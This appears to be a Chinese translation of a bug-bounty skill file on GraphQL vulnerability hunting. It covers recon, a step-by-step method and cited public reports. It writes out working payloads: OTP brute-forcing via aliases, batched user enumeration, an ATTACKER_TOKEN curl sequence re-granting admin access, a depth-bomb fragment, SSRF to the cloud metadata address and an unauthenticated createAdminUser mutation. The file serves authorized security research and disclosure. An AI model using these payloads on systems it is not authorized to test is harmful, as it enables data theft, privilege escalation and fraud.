---
name: hunt-graphql
description: Hunting skill for graphql vulnerabilities. Built from 26 cited public bug bounty reports across IDOR via node() / GID, mutation IDOR including AI/LLM features, cross-tenant IDOR, SSRF via argument, batching-DoS, query-cost-bypass, SQLi via argument, broken-object-level-authz, auth-bypass via unscoped mutations, and PII exposure from missing field-level authz. Use when hunting graphql on any target.
sources: hackerone_public, github, gitlab_security
report_count: 26
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-graphql/SKILL.md](../../../../skills/hunt-graphql/SKILL.md)

## 高价值目标

GraphQL 漏洞价值很高，因为攻击面既广又深——单个端点就可能暴露整个数据模型、权限提升路径和跨 API 状态混淆。最高赏金出现在：

- **平台 API**（GitHub、Shopify、Stripe 级别目标），其中 GraphQL mutation 与管理相同资源的 REST API 交互
- **GraphQL mutation 与 REST 端点之间的竞态条件**，其状态同步不是原子的——这类问题稳定达到中到高严重等级
- **授权持久化缺陷**，团队/组织/仓库成员关系状态由一个 API 控制，却可被另一个 API 读取/写入
- **B2B SaaS 平台**，一个租户可通过 schema 遍历影响另一个租户 = 严重
- **内部管理 GraphQL 端点**意外暴露给低权限用户

GitHub 的报告展示了这种高价值模式：**本应被撤销的权限因为两个 API 对事实来源的判断不一致而持续存在**。

---

## 攻击面信号

**URL 模式：**

```
/graphql
/api/graphql
/v1/graphql
/query
/gql
/graph
/api/v2/graphql
/internal/graphql
```

**响应头：**

```
Content-Type: application/json  (with query body)
X-Request-Id + no REST-style path params = likely GraphQL
```

**JavaScript 源码模式：**

```js
// grep for these in JS bundles
"query {"
"mutation {"
"__typename"
"apollo"
"ApolloClient"
"graphql-tag"
"gql`"
"operationName"
"GRAPHQL_URI"
```

**技术栈信号：**

- JS 包中的 Apollo Server/Client
- React 应用中的 Relay
- `graphene` 或 `strawberry`（Python）、`graphql-ruby`、`gqlgen`（Go）、`Lighthouse`（Laravel）
- Burp 历史记录中带有 `{"query": "..."}` 请求体形式的 POST 请求
- 任何响应中出现 `__schema` 或 `__type` = 确认是 GraphQL

**侦察来源：**

- `github.com` 搜索：`"graphql" site:target.com`
- 用 Wayback Machine 查找 `/graphql` 路径
- 使用 `LinkFinder` 或 `getallurls` 扫描 JS 包

---

## 分步挖掘方法论

1. **发现端点**——爬取 JS 包，检查 `/graphql`、`/api/graphql`，审查 Burp 被动扫描中带有查询字段的 `application/json` POST 请求

2. **测试 introspection**——发送完整的 introspection 查询。即使被拦截，也尝试字段级枚举：

   ```graphql
   { __typename }
   ```

   如果该查询有返回，说明 introspection 可能只是被部分拦截，schema 仍然可被发现

3. **绘制完整 schema**——使用 `InQL`（Burp 扩展）或 `graphql-voyager` 可视化关系。重点寻找：
   - 修改所有权、权限或成员关系的 mutation
   - 镜像 REST API 功能的 mutation

4. **识别 REST/GraphQL 重叠**——记录每一个既能通过 REST 又能通过 GraphQL 修改的资源。这些双写面就是你的竞态条件（RC）目标。

5. **逐个 mutation 测试授权边界**——以低权限用户重放 mutation。服务器是否执行了与等效 REST 调用相同的授权？

6. **挖掘跨 API 状态不同步**——寻找以下序列：
   - REST 操作本应撤销访问
   - GraphQL mutation 重新授予或保留该访问
   - 测试顺序：先 REST → GraphQL → 检查状态；然后先 GraphQL → REST → 检查状态

7. **测试角色/成员关系变更后的权限持久化**——通过 REST 移除用户，然后对该资源调用相应的 GraphQL mutation。通过两个 API 查询当前状态并比较。

8. **探测节点 ID 中的 IDOR**——GraphQL 全局 ID 常编码对象类型 + ID。跨对象边界和跨账户上下文交换 ID。

9. **检查批量查询滥用**——发送操作数组以绕过速率限制或放大枚举。

10. **记录精确的复现链**——对于竞态条件缺陷，涉及时间顺序的步骤必须能确定性地复现。

---

## Payload 与检测模式

**完整 Introspection 查询：**

```graphql
{
  __schema {
    types {
      name
      fields {
        name
        type {
          name
          kind
        }
      }
    }
  }
}
```

**最小 Introspection 探测（绕过尝试）：**

```graphql
{ __typename }
```

**curl introspection 测试：**

```bash
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer YOUR_TOKEN" \
  -d '{"query":"{ __schema { queryType { name } } }"}' | jq .
```

**字段建议探测（绕过盲目 introspection 拦截）：**

```graphql
{ unknownField }
```

如果响应返回 `"Did you mean: [realFieldName]?"`——即使 introspection 被禁用，schema 仍可枚举。

**批量查询放大：**

```json
[
  {"query": "{ user(id: 1) { email } }"},
  {"query": "{ user(id: 2) { email } }"},
  {"query": "{ user(id: 3) { email } }"}
]
```

**订阅劫持（跨用户通道访问）：**

```graphql
subscription { messageAdded(channelId: "OTHER_USERS_CHANNEL") { content sender { email } } }
```

如果订阅缺少按用户的隔离范围，攻击者就能收到其他用户频道或会话的实时事件。

**通过别名批处理实现多验证码 OTP/2FA 暴力破解：**

```graphql
mutation { 
  v1: verifyOtp(code:"000001"){token} 
  v2: verifyOtp(code:"000002"){token}
  v3: verifyOtp(code:"000003"){token}
}
```

单个 GraphQL 请求用不同 OTP 码为同一 mutation 起别名。结合并行 HTTP，可绕过按请求的速率限制，并把暴力破解尝试压缩进更少的网络往返中。

**竞态条件不同步测试模式（伪序列）：**

```bash
# Step 1: Grant access via REST
curl -X PUT https://api.target.com/repos/ORG/REPO/teams/TEAM \
  -H "Authorization: token ADMIN_TOKEN" \
  -d '{"permission":"admin"}'

# Step 2: Revoke via REST  
curl -X DELETE https://api.target.com/repos/ORG/REPO/teams/TEAM \
  -H "Authorization: token ADMIN_TOKEN"

# Step 3: Re-assert via GraphQL mutation
curl -X POST https://api.target.com/graphql \
  -H "Authorization: bearer ATTACKER_TOKEN" \
  -d '{"query":"mutation { updateTeamsRepository(input: {repositoryId: \"REPO_ID\", teamId: \"TEAM_ID\", permission: ADMIN}) { clientMutationId } }"}'

# Step 4: Verify persistent access
curl https://api.target.com/repos/ORG/REPO/teams \
  -H "Authorization: token ADMIN_TOKEN"
```

**在 JS 包中 grep GraphQL：**

```bash
grep -Eo '(query|mutation|subscription)\s+\w+\s*[\({]' bundle.js
grep -Eo '"(/[a-z0-9/_-]*graphql[a-z0-9/_-]*)"' bundle.js
```

**GraphQL introspection 与审计工具：**

```bash
# InQL (Burp extension) — visualize GraphQL schema and relationships
inql -t https://target/graphql --generate-queries

# Clairvoyance — brute-force field names when introspection is disabled
python3 clairvoyance.py -u https://target/graphql -H "Authorization: Bearer TOKEN" -w wordlist.txt -o schema.json

# GraphQL Cop — scan for common misconfigurations (introspection enabled, no depth limits, etc.)
# Install from source — the PyPI `graphql-cop` name is a quarantined third party, not the author's:
#   git clone https://github.com/dolevf/graphql-cop && python3 -m pip install -r graphql-cop/requirements.txt
python3 graphql-cop.py -t https://target/graphql
```

---

## 常见根因

1. **双写且无原子锁**——开发者在 REST 和 GraphQL 中各自独立实现相同的资源修改。两个系统都不知道对方对该资源的存在。状态更新没有串行化或比较。

2. **不一致的授权中间件**——REST 端点经过一个认证层（例如中间件链），GraphQL resolver 经过不同的 resolver 级检查。同样的操作，不同的执行方式。

3. **将 GraphQL 作为“新 REST”迁移**——团队添加镜像 REST 功能的 GraphQL mutation，却未审计权限模型。GraphQL 版本不够成熟，会跳过 REST 版本随时间累积的检查。

4. **生产环境保留 introspection**——框架默认设置（Apollo、Graphene）在所有环境中启用 introspection。开发者忘记关闭，把它当作“只是文档”。

5. **信任节点 ID 而未重新授权**——GraphQL 全局 ID（`base64("ObjectType:123")`）被解码并信任，却没有验证请求用户是否有权访问该特定对象。

6. **Mutation 副作用未被镜像**——当 REST 操作触发级联效果（例如移除团队级联到撤销权限）时，等效的 GraphQL mutation 不会触发同样的级联。

---

## 绕过技术

**防御：introspection 已禁用**

- 通过字段建议错误绕过——发送无效字段名并解析 "did you mean X?" 响应
- 使用 `clairvoyance` 对照词表暴力枚举字段名
- 检查 JS 包中是否有可揭示 schema 的硬编码查询字符串

**防御：深度限制**

- 使用片段展开（fragment spread）增加有效深度而不触发限制器：

```graphql
fragment F on User { repos { teams { members { ...F } } } }
```

**防御：按 IP 限速**

- 使用批量操作（一个 POST 中的查询数组）
- 分散到多个已认证会话

**防御：mutation 上的认证检查**

- 使用不同权限层级的令牌测试（viewer、member、admin）
- 未认证测试——部分 mutation 根本不检查会话
- 使用*不同组织*的令牌测试——多租户 IDOR

**防御：WAF 拦截 `__schema`**

- 为 introspection 字段起别名：

```graphql
{ s: __schema { t: types { n: name } } }
```

- 使用 HTTP 参数污染或替代 content-type 头

**防御：操作白名单（persisted queries）**

- 检查当 `extensions.persistedQuery` 哈希不匹配时，服务器是否会回退到临时查询
- 寻找未加入白名单的端点（dev、staging、内部代理）

### 别名批处理：何时能赢得竞态，何时不能

一种常见说法是“别名批处理可以攻破按用户速率限制和双花防护”。它是否真能奏效取决于 **resolver 执行模型**：

| Resolver 类型                    | 别名 mutation 的行为                     | 别名批处理能赢得竞态？                      |
| -------------------------------- | ---------------------------------------- | ------------------------------------------- |
| 多线程 / `DataLoader` 批处理异步 | 别名并发执行，通过批处理共享状态         | **是**——单个 HTTP 请求可将竞态目标放大 N 次 |
| 单线程 / 每请求单数据库连接      | 别名串行执行；第一个 mutation 就会关上门 | **否**——需结合并行 HTTP                     |
| 分布式网关（Apollo Federation）  | 子查询并发分派到各子图                   | 取决于各子图                                |

**验证示例（单线程 Flask + SQLite resolver）：**

- 单个请求中的 10 个别名 `redeemCoupon` mutation → 只有 `r1` 成功，r2-r10 以 `already_redeemed` 失败。仅靠别名批处理是不够的。
- 同样的 10 个 mutation 以 **20 个并行 HTTP POST** 发送 → 20 次成功（用 $100 优惠券获得 $2000）。

**操作者规则：** 将别名批处理视为单 RTT 侦察原语。对于竞态目标利用，需结合 `hunt-race-condition` 的并行 HTTP / Turbo Intruder 单包攻击。已在 `docs/verification/phase2e-jwt-graphql-race.md` 的 Test 11 与 Test 12 对比中验证。

---

## Gate 0 验证

1. **攻击者现在能做什么？**
   必须是具体操作：访问不应看到的数据、在权限撤销后仍保留权限、修改其他用户的资源。仅“schema 可见”远远不够——schema 解锁了什么？

2. **受害者失去了什么？**
   必须是真实资产：数据机密性、访问控制完整性、组织安全保证。对于竞态条件模式：组织管理员失去了“移除团队即撤销所有访问”的保证。这是对安全契约的违背。

3. **能否从零开始在 10 分钟内复现？**
   对于竞态条件/状态不同步缺陷：写出精确的 curl 序列。运行两次。如果权限确定性地持续存在（而非依赖时序的偶发不稳定），就值得报告。如果依赖毫秒级时机运气，记录时间窗口并在低负载时段测试。

---

## 真实影响示例

**场景 A——移除团队后隐蔽地保留管理员权限（GitHub 模式）**
攻击者曾通过团队成员关系合法拥有仓库管理员权限，随后被组织管理员通过 REST API 移除。在移除完成之前，攻击者调用 `updateTeamsRepository` GraphQL mutation 将其团队重新关联为管理员权限。REST 移除与 GraphQL 重新授权之间产生不同步：UI 显示团队已被移除，但 GraphQL 状态保留了管理员级访问。攻击者得以无限期隐蔽地保持对仓库的写访问——推送代码、读取 CI/CD 中的密钥——且不会出现在团队成员列表中。这种状态会持续越过组织审计。

**场景 B——通过仓库转移竞态隐蔽获取访问（GitHub 模式）**
拥有管理员权限的攻击者通过 REST API 发起向另一个组织的仓库转移。在转移期间或之后，他们对已转移仓库的 ID 调用 `updateTeamsRepository`。由于 GraphQL mutation 对当前组织所有权状态的校验与 REST 转移事件不一致，原攻击者的团队保留了管理员访问，而该仓库此时已属于另一个组织。接收方组织看不到这个团队关联。攻击者可以从一个与自己毫无合法关系的组织中窃取知识产权。

**场景 C——introspection 作为侦察前提（Shopify 模式）**
在有意启用 introspection 的平台（按项目规则），漏洞挖掘者绘制完整 schema 后发现文档未公开的 `fulfillmentOrderMove` 和 `inventoryAdjust` mutation。这些 mutation 以商户 ID 为参数，schema 中看不到任何范围校验。这次侦察直接促成了针对商户间数据隔离的定向 IDOR 测试——introspection 本身是零严重性，但它是通往严重发现项的入口。

---

## 已公开披露报告引用（回填 +9——2019-2024）

以下真实且经过验证的漏洞赏金 / 协调披露案例将本技能扩展到最初的 3 个内部参考之外。每个案例都是独立的 GraphQL 子类，并在所引用的报告中记录了可工作的 PoC。

4. **HackerOne——通过 GraphQL `User` 类型泄露机密用户数据**（[H1 #489146](https://hackerone.com/reports/489146)）
   - 子类：字段级授权失效（PII 泄露）
   - Payload：直接 `user(id:...)` 查询返回了 `email`、`backup_codes_hash`、`facebook_user_id`、`account_recovery_phone_number_verified_at`、`totp_enabled`
   - 根因：后端迁移引入了没有字段级授权检查的 GraphQL `User` 类型；任何已认证用户都能枚举所有用户的 PII
   - 年份：2019——**$20,000**，1,028 个赞

5. **HackerOne——`DestroyLlmConversation` mutation 的 IDOR（Copilot 预发布版）**（[H1 #2218334](https://hackerone.com/reports/2218334)）
   - 子类：AI/LLM 功能上的 mutation IDOR
   - Payload：`mutation { destroyLlmConversation(input:{id:"<victim_conv_id>"}) { … } }`
   - 根因：新上线的 LLM 会话 mutation 未带授权装饰器；任何用户都能销毁任意会话
   - 年份：2023——发布前被捕获，无赏金（202 个赞）

6. **Shopify——`BillingDocumentDownload` 跨租户 IDOR**（[H1 #2207248](https://hackerone.com/reports/2207248)）
   - 子类：跨租户 relay GID 上的 IDOR
   - Payload：`query { billingDocumentDownload(id:"gid://shopify/BillingInvoice/<other_shop_id>") { url } }`
   - 根因：`BillingInvoice` resolver 对请求者的商店做了授权，但没有验证该发票属于该商店
   - 年份：2024——**$5,000**，175 个赞

7. **Shopify——通过负成本绕过速率限制**（[H1 #481518](https://hackerone.com/reports/481518)）
   - 子类：查询成本计算滥用（别名批处理的同类模式）
   - Payload：`query { products(first:-100) { … } }`——负数 `first` 产生负的查询成本贡献，每次调用都会重新填满漏桶
   - 根因：查询成本计算器没有以零为下限；负值从已消耗预算中扣减
   - 年份：2019——**$1,000**

8. **Stripe——通过 `UpdateAtlasApplicationPerson` 实现跨租户 IDOR**（[H1 #1066203](https://hackerone.com/reports/1066203)）
   - 子类：mutation 上的跨租户 IDOR
   - Payload：`mutation { updateAtlasApplicationPerson(input:{personId:"<victim_person_id>", …}) }`——在另一商户的 Stripe Atlas 申请中添加/修改联合创始人
   - 根因：mutation 仅限定“是某个商户的管理员”，而非“是拥有此人的那个商户的管理员”
   - 年份：2020——赏金未披露（已解决）

9. **EXNESS——GraphQL `allTicks` 查询中的 SSRF**（[H1 #1864188](https://hackerone.com/reports/1864188)）
   - 子类：通过 GraphQL 参数触发的 SSRF
   - Payload：`query { allTicks(source:"http://169.254.169.254/latest/meta-data/") { … } }`——`source` 参数被传入服务端 HTTP 客户端
   - 根因：GraphQL 字段接受 URL 参数并直接解引用，没有 scheme/host 白名单
   - 年份：2023——**$3,000**，249 个赞

10. **EXNESS——GraphQL 属性批处理 DoS**（[H1 #2293642](https://hackerone.com/reports/2293642)）
    - 子类：未认证端点上的批处理 / 深层属性放大 DoS
    - Payload：单个 HTTP 请求包含 N 个批量操作，每个操作请求深度嵌套的属性树，持续发送直至源站 OOM
    - 根因：未认证的 `/graphql` 没有查询深度、查询复杂度或批次大小限制
    - 年份：2024——赏金未披露（已解决）

11. **GitLab——通过 `runnerUpdate` 挂载恶意 runner（CVE-2023-2478）**（[Advisory](https://about.gitlab.com/releases/2023/05/05/critical-security-release-gitlab-15-11-2-released/)）
    - 子类：mutation 上的认证绕过 / 缺少项目范围校验
    - Payload：`mutation { runnerUpdate(input:{id:"<attacker_runner_gid>", associatedProjects:["<victim_project_gid>"]}) }`
    - 根因：`runnerUpdate` 没有检查调用者对目标项目是否具有 Maintainer 权限——任何用户都能绑定其恶意 runner 并截获 CI 作业（构建密钥、代码执行）
    - 年份：2023——严重，CVSS 9.6（H1 赏金未披露；GitLab 关键级别通常为 $20k–$35k）

12. **AS Watson——通过不受限制的 `createAdminUser` mutation 实现认证绕过**（[HackerOne blog](https://www.hackerone.com/blog/how-graphql-bug-resulted-authentication-bypass)）
    - 子类：无需认证即可访问的敏感 mutation（借助 introspection 发现）
    - Payload：`mutation { createAdminUser(input:{email:"x@x", role:"ADMIN", password:"…"}) { token } }`，在通过 introspection 枚举 schema 后以未认证方式调用
    - 根因：schema 缺少按字段的授权指令；`createAdminUser` 暴露给公共角色
    - 年份：2023——HackerOne Ambassador World Cup 的“Best Bug”奖

---

## 相关技能与利用链

- **`hunt-idor`**——GraphQL `node(id:)` 和全局 relay ID resolver 是 IDOR 工厂：形式相同，却缺少范围限定。利用链原语：GraphQL introspection + IDOR（`node()` resolver）→ 通过 base64 解码的 type:id 重放获取跨租户数据。
- **`hunt-api-misconfig`**——GraphQL mutation 极易出现批量赋值（mass assignment）：客户端发送完整输入对象，服务器直接合并。利用链原语：GraphQL mutation + 额外字段（`isAdmin:true`、`verified:true`）→ 批量赋值 → 角色提升。
- **`hunt-business-logic`**——GraphQL 别名允许在一个请求中调用同一 mutation N 次，绕过按请求的速率限制。利用链原语：别名 mutation + 业务逻辑缺陷 → 在单个网络往返中兑换优惠券 N 次。
- **`hunt-race-condition`**——GraphQL 批处理将 N 个 mutation 压缩到一个 HTTP 包中——是完美的单包竞态载体。利用链原语：GraphQL 批处理 + 竞态 → 缺少原子更新 → 双花余额。
- **`security-arsenal`**——加载 GraphQL Payload Pack：introspection 查询、schema 建议错误探测、别名放大模板、深度炸弹 DoS payload、批量攻击模板。
- **`triage-validation`**——应用 Body-Diff 规则：仅有 introspection 属于信息性发现；提交前必须提供具体的跨租户读取或带影响的 mutation PoC。
